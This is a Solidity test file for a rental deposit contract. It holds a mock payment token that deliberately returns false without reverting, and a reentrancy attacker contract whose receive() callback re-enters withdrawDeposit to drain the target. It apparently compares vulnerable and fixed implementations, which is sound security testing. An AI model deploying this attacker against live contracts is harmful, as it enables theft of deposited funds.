// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IRentalToken} from "../../src/IRentalToken.sol";

interface IRental {
    function deposit() external payable;
    function buyRentalCredits(uint256 amount) external;
    function bookEquipment(uint256 securityDeposit) external;
    function returnEquipment(address renter, uint256 securityDeposit) external;
    function withdrawDeposit() external;
    function withdrawPartial(uint256 amount) external;
    function setDiscountBps(uint256 bps) external;
    function quoteDiscount(uint256 fee) external view returns (uint256);
    function deposits(address user) external view returns (uint256);
    function locked(address user) external view returns (uint256);
    function rentalCredits(address user) external view returns (uint256);
    function discountBps() external view returns (uint256);
}

/// Test double, not a production ERC20: can deliberately return false without reverting.
contract RentalPaymentToken is IRentalToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address user, uint256 amount) external {
        balanceOf[user] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external override returns (bool) {
        if (balanceOf[from] < amount || allowance[from][msg.sender] < amount) return false;
        balanceOf[from] -= amount;
        allowance[from][msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// The same attacker is used against both implementations, without changing the attack.
contract RefundReentrantRenter {
    IRental public immutable target;
    uint256 public attempts;
    uint256 public successfulReentries;

    constructor(IRental rental) {
        target = rental;
    }

    function attack() external payable {
        require(msg.value == 1 ether, "Attack seed must be 1 ETH");
        target.deposit{value: msg.value}();
        target.withdrawDeposit();
    }

    receive() external payable {
        if (address(target).balance >= 1 ether) {
            attempts++;
            // Catch a rejected callback so the initial legitimate refund can succeed.
            (bool ok,) = address(target).call(abi.encodeCall(IRental.withdrawDeposit, ()));
            if (ok) successfulReentries++;
        }
    }
}

